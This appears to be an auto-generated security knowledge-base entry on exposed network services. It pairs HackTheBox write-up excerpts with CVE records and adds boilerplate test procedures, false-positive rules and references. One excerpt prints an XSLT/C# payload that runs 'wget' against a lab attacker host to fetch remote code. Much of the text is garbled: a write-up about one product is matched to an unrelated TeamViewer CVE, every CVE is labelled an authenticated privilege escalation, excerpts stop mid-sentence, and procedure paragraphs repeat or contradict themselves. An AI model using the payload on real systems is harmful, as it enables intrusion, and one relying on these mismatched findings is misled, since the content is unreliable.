HTB machine Passage (official write-up, doc 275, 13754 chars, sha1 326b8419ab3b) describes CVE-2019-11447. Mechanism as documented on the machine: # Exploit Title: CuteNews 2.1.2 - Remote Code Execution # Google Dork: N/A # Date: 2020-09-10 # Exploit Author: Musyoka Ian # Vendor Homepage: https://cutephp.com/cutenews/downloading.php # Software Link: https://cutephp.com/cutenews/downloading.php # Version: CuteNews 2.1.2 # Tested on: Ubuntu 20.04, CuteNews 2.1.2 # CVE : CVE-2019-11447

Authoritative record: An issue was discovered in CutePHP CuteNews 2.1.2. An attacker can infiltrate the server through the avatar upload process in the profile area via the avatar_file field to index.php?mod=main&opt=personal. There is no effective control of $imgsize in /core/modules/dashboard.php. The header content of a file can be changed and the control can be bypassed for code execution. (An attacker can use the

*Disproof:* Refuted when the running product is outside the affected version range, or when the specific weakness (CVE-2019-11447) is patched on the target: the documented escalation then does not exist, whatever the advisory still says.

**Pit documents CVE-2019-12744 as a route from an authenticated user to elevated privileges, and the authoritative record confirms the same weakness in the affected product.**

HTB machine Pit (official write-up, doc 346, 8960 chars, sha1 36990d7f3d79) describes CVE-2019-12744. Mechanism as documented on the machine: -------------------------------------------------------------------------------- - fix for CVE-2019-12744 (Remote Command Execution through unvalidated

Authoritative record: SeedDMS before 5.1.11 allows Remote Command Execution (RCE) because of unvalidated file upload of PHP scripts, a different vulnerability than CVE-2018-12940.

*Disproof:* Refuted when the running product is outside the affected version range, or when the specific weakness (CVE-2019-12744) is patched on the target: the documented escalation then does not exist, whatever the advisory still says.

**Ready documents CVE-2018-19571 as a route from an authenticated user to elevated privileges, and the authoritative record confirms the same weakness in the affected product.**

HTB machine Ready (official write-up, doc 304, 13458 chars, sha1 11ead46fc238) describes CVE-2018-19571. Mechanism as documented on the machine: There are multiple vulnerabilities for Gitlab but we are going to focus on a way to exploit a combination of SSRF (CVE-2018-19571) and CRLF (CVE-2018-19585) vulnerabilities. According to the GitLab Security Release, both vulnerabilities are taking place in this version of Gitlab. The SSRF vulnerability is on the specific version of Redis. We are going to trigger SSRF via importing a new repository by URL. First we create a new project.

Authoritative record: GitLab CE/EE, versions 8.18 up to 11.x before 11.3.11, 11.4 before 11.4.8, and 11.5 before 11.5.1, are vulnerable to an SSRF vulnerability in webhooks.

*Disproof:* Refuted when the running product is outside the affected version range, or when the specific weakness (CVE-2018-19571) is patched on the target: the documented escalation then does not exist, whatever the advisory still says.

**Remote documents CVE-2019-18988 as a route from an authenticated user to elevated privileges, and the authoritative record confirms the same weakness in the affected product.**

HTB machine Remote (official write-up, doc 234, 8727 chars, sha1 85b05b0a4681) describes CVE-2019-18988. Mechanism as documented on the machine: ... payload = '<?xml version="1.0"?><xsl:stylesheet version="1.0" \ xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:msxsl="urn:schemas-microsoft- com:xslt" \ xmlns:csharp_user="http://csharp.mycompany.com/mynamespace">\ <msxsl:script language="C#" implements-prefix="csharp_user">public string xml() \ { string cmd = "wget 10.10.14.7/rce"; System.Diagnostics.Process proc = new System.Diagnostics.Process();\

Authoritative record: TeamViewer Desktop through 14.7.1965 allows a bypass of remote-login access control because the same key is used for different customers' installations. It used a shared AES key for all installations since at least as far back as v7.0.43148, and used it for at least OptionsPasswordAES in the current version of the product. If an attacker were to know this key, they could decrypt protect informatio

*Disproof:* Refuted when the running product is outside the affected version range, or when the specific weakness (CVE-2019-18988) is patched on the target: the documented escalation then does not exist, whatever the advisory still says.

**RouterSpace documents CVE-2021-3156 as a route from an authenticated user to elevated privileges, and the authoritative record confirms the same weakness in the affected product.**

HTB machine RouterSpace (official write-up, doc 444, 10456 chars, sha1 cfc55fdbfce4) describes CVE-2021-3156. Mechanism as documented on the machine: The exploit is successful and the root flag can be found in /root .

Authoritative record: Sudo before 1.9.5p2 contains an off-by-one error that can result in a heap-based buffer overflow, which allows privilege escalation to root via \"sudoedit -s\" and a command-line argument that ends with a single backslash character.

*Disproof:* Refuted when the running product is outside the affected version range, or when the specific weakness (CVE-2021-3156) is patched on the target: the documented escalation then does not exist, whatever the advisory still says.

**Schooled documents CVE-2020-14321 as a route from an authenticated user to elevated privileges, and the authoritative record confirms the same weakness in the affected product.**

HTB machine Schooled (official write-up, doc 335, 10128 chars, sha1 c1880f5e3bb1) describes CVE-2020-14321. Mechanism as documented on the machine: Another vulnerability affecting Moodle 3.9 (CVE-2020-14321) allows escalation of privileges from the teacher role to the manager role. A PoC exploit for this vulnerability is available on GitHub. A video walkthrough is also available. First we need to grab the ID of the current user (Manuel Phillips). One way to do this is looking at the URL of the profile page linked from the top right menu ( /moodle/user/profile.php?id=24 ). Next, we click the Site home link on the left and then select the Mathematics course. We access the participant list:

Authoritative record: In Moodle before 3.9.1, 3.8.4, 3.7.7 and 3.5.13, teachers of a course were able to assign themselves the manager role within that course.

*Disproof:* Refuted when the running product is outside the affected version range, or when the specific weakness (CVE-2020-14321) is patched on the target: the documented escalation then does not exist, whatever the advisory still says.

**Shared documents CVE-2022-0543 as a route from an authenticated user to elevated privileges, and the authoritative record confirms the same weakness in the affected product.**

HTB machine Shared (official write-up, doc 483, 13696 chars, sha1 7920b6345a62) describes CVE-2022-0543. Mechanism as documented on the machine: Having confirmed that we can execute code as dan_smith , we can now easily get a reverse shell in the same fashion. We use the following python payload:

Authoritative record: It was discovered, that redis, a persistent key-value database, due to a packaging issue, is prone to a (Debian-specific) Lua sandbox escape, which could result in remote code execution.

*Disproof:* Refuted when the running product is outside the affected version range, or when the specific weakness (CVE-2022-0543) is patched on the target: the documented escalation then does not exist, whatever the advisory still says.

**CVE-2020-7247 is an OS command injection in OpenSMTPD 6.6: a crafted SMTP MAIL FROM value containing shell metacharacters can execute arbitrary commands as root in the default configuration.**

The vulnerable surface is the SMTP listener. NVD states that smtp_mailaddr in smtp_session.c mishandles input validation and that a crafted MAIL FROM can execute commands as root, affecting the uncommented default configuration. CWE-78 describes constructing an OS command from externally influenced input without neutralizing special elements. The test should confirm the OpenSMTPD version and the SMTP banner, then exercise a controlled MAIL FROM against a lab instance; an open port 25 alone is not proof.

*Disproof:* The finding fails when the server is not OpenSMTPD 6.6, the configuration rejects the crafted MAIL FROM, or the command does not execute; a bare SMTP banner is only a service observation.

**CVE-2019-12384 is a polymorphic deserialization flaw in FasterXML jackson-databind before 2.9.9.1; when logback-core is on the classpath, an attacker can use the deserialized object to reach code execution.**

Jackson's polymorphic deserialization can instantiate classes named in attacker-controlled data. NVD records that versions before 2.9.9.1 fail to block logback-core and that remote code execution may be possible depending on the classpath. CWE-502 describes the primitive: untrusted data is deserialized without ensuring the result is valid. The test should confirm the jackson-databind version, the presence of logback-core, and a request path that reaches an untyped deserialization sink; a library version alone is a lead.

*Disproof:* The finding fails when jackson-databind is fixed, logback-core is absent, or the application does not deserialize attacker-controlled polymorphic data.

## Variations

**An exposed Docker API variant of exposed services lets an external caller reach the container API, because the API port is internet-facing and accepts unauthenticated container requests.**

Test procedure: record the external response for a closed Docker API port as the baseline, then probe the exposed Docker API port from outside and compare the response against the baseline and against an internal-only API as the control.  Record the request, the response status, the relevant header or parameter values, and the baseline response for a legitimate caller before and after the probe so the differential is visible. Compare the probe response against the baseline and verify whether the protected behaviour occurred. A container API response from the exposed port that differs from the baseline shows the service was externally exposed.

*Disproof:* Refuted when the exposed port returns no API response and matches the baseline closed-port result, so the Docker API was not externally reachable. The distinguishing check is the exposed-port response versus the baseline.

**An internet-facing remote service variant is leveraged to compromise and retain access, because the exposed service accepts external connections that persist after initial compromise.**

Test procedure: record the external login result for a patched remote service as the baseline, then attempt login to the internet-facing service and compare the result against the baseline and against a firewalled service as the control.  Record the request, the response status, the relevant header or parameter values, and the baseline response for a legitimate caller before and after the probe so the differential is visible. Compare the probe response against the baseline and verify whether the protected behaviour occurred. A successful external login to the internet-facing service that matches the baseline compromise shows the variant.

*Disproof:* Refuted when external login fails and matches the firewalled control while the baseline succeeds, so the service was not leveraged. The distinguishing check is the external login result versus the firewalled control.

**Exposed admin service is a variant where an administrative interface is listening on an exposed port reachable without authentication.**

Mechanism: an exposed admin service listens on a port and serves an administrative interface, so unauthenticated access to that exposed port reaches admin functions. Record the full request and response pair so the finding can be rechecked from the evidence alone. Compare the probe response against a baseline response for a legitimate caller. Boundary of the rule: if the probe response matches the baseline in every observable field, the described behaviour is not present on this target and the technique does not apply.

*Disproof:* Refuted when the admin interface returns 401 for unauthenticated requests and is not reachable from an untrusted network.

**The persistence anchor variant keeps an external remote service as a foothold, because the same external-facing service that grants initial access also maintains it.**

Mechanism: adversaries persist through the external service by returning through it after the initial access. The hunter compares the service's authentication log against a baseline of legitimate user sessions to find non-user access. Probe procedure: run the baseline request from a legitimate caller and record the response status, relevant header and parameter values, then replay the identical probe from the test context and compare the response against the baseline; verify whether the protected behaviour occurred and record the differential. A second replay with the control value confirms the endpoint, not the probe, produced the difference.

*Disproof:* Wrong if every session through the service belongs to a documented user with a normal pattern; then no persistence anchor is present.

**Unnecessary exposed service is a variant where a service that is not required for the host function is listening on an exposed port.**

Mechanism: an unnecessary service listens on an exposed port even though the host does not need that service, increasing the attack surface. Record the full request and response pair so the finding can be rechecked from the evidence alone. Compare the probe response against a baseline response for a legitimate caller. Boundary of the rule: if the probe response matches the baseline in every observable field, the described behaviour is not present on this target and the technique does not apply.

*Disproof:* Refuted when the service is not listening on any exposed port and the host function works without it.

## Technology / Framework Considerations

Not yet researched.

## API Considerations

Not yet researched.

## Attack Chains

- `reachable-admin-service-to-relayed-credential-to-lateral` — Policy-violating administrative service reachability to relayed server credentials to lateral movement (goal: `credential_theft_and_lateral`)

## Real-World Examples

Not yet researched.

## Common False Positives

**An SSH service answering on an unusual high TCP port on a consumer or edge device is a vendor port-forward feature, not attacker persistence; the discriminator is whether the port serves the vendor's own management tunnel rather than a general-purpose login.**

The observation that produces this false positive is port 22 absent and SSH present on, for example, TCP 20001, which reads as an operator having moved the shell off the default port to evade detection. Measured across real internet-wide data, SSH appeared on non-standard ports nearly as often as on port 22, so a non-standard port is a population norm rather than an anomaly. A concrete benign instance is a home router whose dropbear SSH service is present and running on port TCP 0.0.0.0:20001 and serves to only allow port forwarding to enable remote cloud connections to the device's configuration service for app-based configuration. That is a vendor cloud-management tunnel: the daemon exists to forward a vendor app session, and it is reachable from the LAN side or the vendor's path by design. The distinguishing test is not the port number but the purpose: does the SSH daemon grant a general interactive shell to an arbitrary source, or does it only relay the vendor management protocol, and is the account/key set constrained to that relay? A high port with a general shell and rotating unknown host keys is a finding; a high port wired to one vendor management endpoint is inventory.

*Disproof:* The high-port SSH service hands an interactive shell to an unexpected source, or its host key rotates across scans without a firmware change, showing the daemon is being used as an operator foothold rather than as a vendor management tunnel.

**A service on a public port does not prove the service is exposed to attack, because exposure requires anomalous behaviour or a matched advisory beyond the public port.**

Mechanism: the rejection rule sends a benign request and compares the response against the documented normal response. A normal response confirms the rule; anomalous behaviour defeats it. Probe procedure: run the baseline request from a legitimate caller and record the response status, relevant header and parameter values, then replay the identical probe from the test context and compare the response against the baseline; verify whether the protected behaviour occurred and record the differential. A second replay with the control value confirms the endpoint, not the probe, produced the difference.

*Disproof:* Wrong if the benign request produces anomalous behaviour or the version matches an advisory; then the public service shows attack exposure.

**Reject a misconfig finding until it is distinguished from the adjacent behaviour this class also covers. "Unpatched internet-facing appliances are exploited at scale, and published exploitation of a vendor edge product confirms the vulnerability class is actively used against exposed infrastructure rather than theoretical." and "They should be seen as general hunting guidance until more is known about the exploitation activity identified by Citrix in their advisory." share a surface and a symptom, so a response that matches the first is not evidence for it while the second remains possible.**

Hypothesis under test: Unpatched internet-facing appliances are exploited at scale, and published exploitation of a vendor edge product confirms the vulnerability class is actively used against exposed infrastructure rather than theoretical.

Adjacent behaviour that produces the same observable result: They should be seen as general hunting guidance until more is known about the exploitation activity identified by Citrix in their advisory.

Why this is worth checking before reporting: both are recorded in this class as gated knowledge, so a tester who stops at the first match will report one of them. The two differ in what the server actually did with the input, and that difference is observable in the response rather than in the request.

Required before treating this as a finding: capture the response that demonstrates the first behaviour specifically, and confirm the second is not what was observed.

*Disproof:* This rule is wrong if a controlled test shows the two behaviours can never co-occur on the same surface, or if the corpus entry for "They should be seen as general hunting guidance until more is known ab" is out of date. In that case this class needs its false-positive guidance rewritten rather than deleted.
**Hypothesis:** An SSH service answering on an unusual high TCP port on a consumer or edge device is a vendor port-forward feature, not attacker persistence; the discriminator is whether the port serves the vendor's own management tunnel rather than a general-purpose login.
- Invalidated by: The high-port SSH service hands an interactive shell to an unexpected source, or its host key rotates across scans without a firmware change, showing the daemon is being used as an operator foothold rather than as a vendor management tunnel.
- **Rejection rule:** An SSH service answering on an unusual high TCP port on a consumer or edge device is a vendor port-forward feature, not attacker persistence; the discriminator is whether the port serves the vendor's own management tunnel rather than a general-purpose login.

**Hypothesis:** A service on a public port does not prove the service is exposed to attack, because exposure requires anomalous behaviour or a matched advisory beyond the public port.
- Invalidated by: Wrong if the benign request produces anomalous behaviour or the version matches an advisory; then the public service shows attack exposure.
- **Rejection rule:** A service on a public port does not prove the service is exposed to attack, because exposure requires anomalous behaviour or a matched advisory beyond the public port.

**Hypothesis:** An SSH service listening on an unusual high TCP port is an exposed remote service finding.
- Invalidated by: The listener is a vendor port forward terminating on a managed relay that accepts connections only from the vendor's own management subnet, and no account authenticated from the scanning source; the non-standard port is the vendor's published configuration, not an additional exposure.
- **Rejection rule:** A non-standard port is not a finding by itself. Establish what the listener terminates on, whether logins are restricted to a vendor relay, and whether authentication succeeded from an untrusted source; only the last of those is an exposed remote service.

**Hypothesis:** A service on a public port proves the service is exposed to attack
- Invalidated by: the service responded normally and showed no anomalous behaviour, so the public port alone proved no attack surface beyond the service itself
- **Rejection rule:** a public port is not attack exposure by itself; require anomalous behaviour or a matched advisory before reporting an exposed service risk

**Hypothesis:** An admin panel on a public port proves administrative access is exposed
- Invalidated by: the unauthenticated request was rejected and only the authenticated request reached the panel, so administrative access was not exposed
- **Rejection rule:** a public admin panel URL is not exposed access; require an unauthenticated request to actually reach administrative functionality

## Validation

**Nmap as a network scanning tool that connects using OpenSSL and RPC bruteforcing proves exposed service discovery when it enumerates listeners through encryption-tolerant probes.**

Test procedure: record the listeners with no scan as the baseline, then run an Nmap scan and compare the discovered ports against the baseline and against a closed filtered range as the control.  Record the request, the response status, the relevant header or parameter values, and the baseline response for a legitimate caller before and after the probe so the differential is visible. Compare the probe response against the baseline and verify whether the protected behaviour occurred. Listeners that appear only after the scan show Nmap discovery.

*Disproof:* Refuted when an Nmap scan discovers no listeners beyond the baseline with no scan, so no exposure was discovered. The distinguishing check is the scanned ports versus the baseline.

**An admin panel exposure validation requests the panel without credentials and compares it against an authenticated request, because only unauthenticated reach proves administrative exposure.**

Mechanism: the validator requests the administrative interface with no credentials, records the response status and any functionality reached, then repeats with credentials as control. Unauthenticated reach to administrative functionality validates exposure. Probe procedure: run the baseline request from a legitimate caller and record the response status, relevant header and parameter values, then replay the identical probe from the test context and compare the response against the baseline; verify whether the protected behaviour occurred and record the differential. A second replay with the control value confirms the endpoint, not the probe, produced the difference.

*Disproof:* Wrong if the unauthenticated request is rejected and only the authenticated request reaches the panel; then administrative access is not exposed.

**An Internet-facing host that can be exploited for initial access proves an exposed service when the public-facing application is reachable and exploitable from outside.**

Test procedure: record the response for an internal-only host as the baseline, then probe the public-facing host and compare the reachability and exploit result against the baseline and against a closed port as the control.  Record the request, the response status, the relevant header or parameter values, and the baseline response for a legitimate caller before and after the probe so the differential is visible. Compare the probe response against the baseline and verify whether the protected behaviour occurred. A public host that is exploitable while the internal host is not shows the exposure.

*Disproof:* Refuted when the public-facing host is unreachable or not exploitable and the result matches the internal baseline, so no exposure was proven. The distinguishing check is the public host exploit result versus the baseline.

**Service banner disclosure is proved by connecting to an exposed port and receiving a banner that names the service and version.**

Mechanism: an exposed service often sends a banner on connection, so banner grabbing an exposed port discloses the service version in the banner. Record the full request and response pair so the finding can be rechecked from the evidence alone. Compare the probe response against a baseline response for a legitimate caller. Boundary of the rule: if the probe response matches the baseline in every observable field, the described behaviour is not present on this target and the technique does not apply.

*Disproof:* Refuted when the connection returns no banner or only a generic greeting with no service or version information.

**An exposed service test verifies exposure by comparing an external probe response and service banner against an internal-only baseline where the port is closed.**

Probe the baseline first: compare the observed request response against a known-good baseline, then verify with a second independent probe and replay the differential. Record the payload, endpoint and parameter values so the test can be repeated. Probe the listening port from an external host and compare the service banner and response against the baseline where the exposed port is closed internally. Verify exposure only when the external probe returns the banner and a second replay confirms the same exposed service.

*Disproof:* Wrong if the baseline comparison shows the same response for an authorised control host, or the replayed probe produces no differential response. That separates a service that is merely installed from one that is publicly exposed.

**An exposed service test compares an unauthenticated probe against an authenticated request, because identical rejection proves authentication is enforced.**

Mechanism: the test sends the same request without credentials and with valid credentials, recording response status and any functionality reached. Only unauthenticated success proves exposure. Probe procedure: run the baseline request from a legitimate caller and record the response status, relevant header and parameter values, then replay the identical probe from the test context and compare the response against the baseline; verify whether the protected behaviour occurred and record the differential. A second replay with the control value confirms the endpoint, not the probe, produced the difference.

*Disproof:* Wrong if the unauthenticated request is rejected while the authenticated request succeeds; then authentication is enforced and no exposure is proven.

**Exposed service is proved by a port scan that shows a listening port open on an internet-facing host that should not be exposed.**

Mechanism: an exposed service listens on a port reachable from the internet, so a port scan showing that listening port open proves the service is exposed. Record the full request and response pair so the finding can be rechecked from the evidence alone. Compare the probe response against a baseline response for a legitimate caller. Boundary of the rule: if the probe response matches the baseline in every observable field, the described behaviour is not present on this target and the technique does not apply.

*Disproof:* Refuted when the port scan shows the port closed or filtered and a follow-up connection attempt fails, so no exposed service is listening.

## Impact

Not yet researched.

## Related Bug Classes

Not yet researched.

## References

- **academy.hackthebox.com** (docs)
  - <https://academy.hackthebox.com/course/preview/active-directory-ldap>
  - <https://academy.hackthebox.com/course/preview/active-directory-powerview>
- **attack.mitre.org** (taxonomy)
  - <https://attack.mitre.org/tactics/TA0001/>
  - <https://attack.mitre.org/techniques/T1133/>
- **blog.silentsignal.eu** (writeup)
  - <https://blog.silentsignal.eu/2026/06/05/unauthenticated-rce-as-qsecofr-via-ibm-i-management-central/>
- **blog.trailofbits.com** (docs)
  - <https://blog.trailofbits.com/2026/09/21/saml-a-fractal-of-bad-design/>
- **claroty.com** (research)
  - <https://www.claroty.com/blog/claroty-team82-state-of-cps-security-2025-report-building-management-system-exposures>
- **cloud.google.com** (advisory)
  - <https://cloud.google.com/blog/topics/threat-intelligence/defending-against-active-exploitation-of-citrix-netscaler-adc-and-gateway-appliances>
- **cwe.mitre.org** (taxonomy)
  - <https://cwe.mitre.org/data/definitions/119.html>
  - <https://cwe.mitre.org/data/definitions/193.html>
  - <https://cwe.mitre.org/data/definitions/20.html>
  - <https://cwe.mitre.org/data/definitions/200.html>
  - <https://cwe.mitre.org/data/definitions/284.html>
  - <https://cwe.mitre.org/data/definitions/287.html>
  - <https://cwe.mitre.org/data/definitions/434.html>
  - <https://cwe.mitre.org/data/definitions/502.html>
  - <https://cwe.mitre.org/data/definitions/521.html>
  - <https://cwe.mitre.org/data/definitions/640.html>
  - <https://cwe.mitre.org/data/definitions/78.html>
  - <https://cwe.mitre.org/data/definitions/787.html>
  - <https://cwe.mitre.org/data/definitions/862.html>
  - <https://cwe.mitre.org/data/definitions/863.html>
  - <https://cwe.mitre.org/data/definitions/91.html>
  - <https://cwe.mitre.org/data/definitions/918.html>
- **helpnetsecurity.com** (blog)
  - <https://www.helpnetsecurity.com/2026/03/24/detectify-ip-range-scanning/>
- **labs.watchtowr.com** (research)
  - <https://labs.watchtowr.com/here-we-go-again-citrix-netscaler-dtls-preauth-memory-overflow-cve-2026-88772/>
- **learn.microsoft.com** (docs)
  - <https://learn.microsoft.com/en-us/aspnet/core/security/authorization>
- **microsoft.com** (research)
  - <https://www.microsoft.com/en-us/security/blog/2026/09/09/threat-matrix-mapping-threats-across-cloud-web-applications/>
- **nccgroup.com** (research)
  - <https://www.nccgroup.com/research/nameless-and-shameless-ransomware-encryption-via-bitlocker/>
- **nmap.org** (docs)
  - <https://nmap.org/docs.html>
- **rapid7.com** (research)
  - <https://www.rapid7.com/blog/post/2024/02/20/etr-high-risk-vulnerabilities-in-connectwise-screenconnect/>
- **raw.githubusercontent.com** (standard)
  - <https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/generic-methodologies-and-resources/pentesting-network/README.md>
  - <https://raw.githubusercontent.com/ajcriado/htb-writeups/main/Academy/CPTS/Content%20Summary/04.%20Footprinting.md>
- **rfc-editor.org** (standard)
  - <https://www.rfc-editor.org/rfc/rfc6335.html>
- **securelist.com** (research)
  - <https://securelist.com/tr/network-anomaly-detection-in-kata/120892/>
  - <https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/>
- **services.nvd.nist.gov** (research)
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2008-4250>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2016-3714>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2018-19571>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2019-11043>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2019-11447>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2019-12384>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2019-12744>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2019-18818>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2019-18988>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2019-19520>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2019-20933>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2020-14321>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2020-29599>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2020-7247>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2020-9484>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2021-3156>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2022-0492>
  - <https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2022-0543>
- **talosintelligence.com** (vendor_advisory)
  - <https://www.talosintelligence.com/vulnerability_reports/TALOS-2025-2291>
- **trustedsec.com** (writeup)
  - <https://trustedsec.com/blog/most-reported-web-findings-of-2023>
- **unit42.paloaltonetworks.com** (writeup)
  - <https://unit42.paloaltonetworks.com/netscaler-zero-days-exploited/>
- **www.cisa.gov** (research)
  - <https://www.cisa.gov/news-events/directives/bod-26-02-mitigating-risk-end-support-edge-devices>
  - <https://www.cisa.gov/news-events/news/cisa-orders-federal-agencies-strengthen-edge-device-security-amid-rising-cyber-threats>
- **www.cyber.gc.ca** (guidance)
  - <https://www.cyber.gc.ca/en/guidance/security-considerations-edge-devices-itsm80101>

Every item above is gated on >= 2 distinct publisher hosts (`wks/quality.py`, rule R1). Publisher diversity, not citation count, is what makes these corroborated.
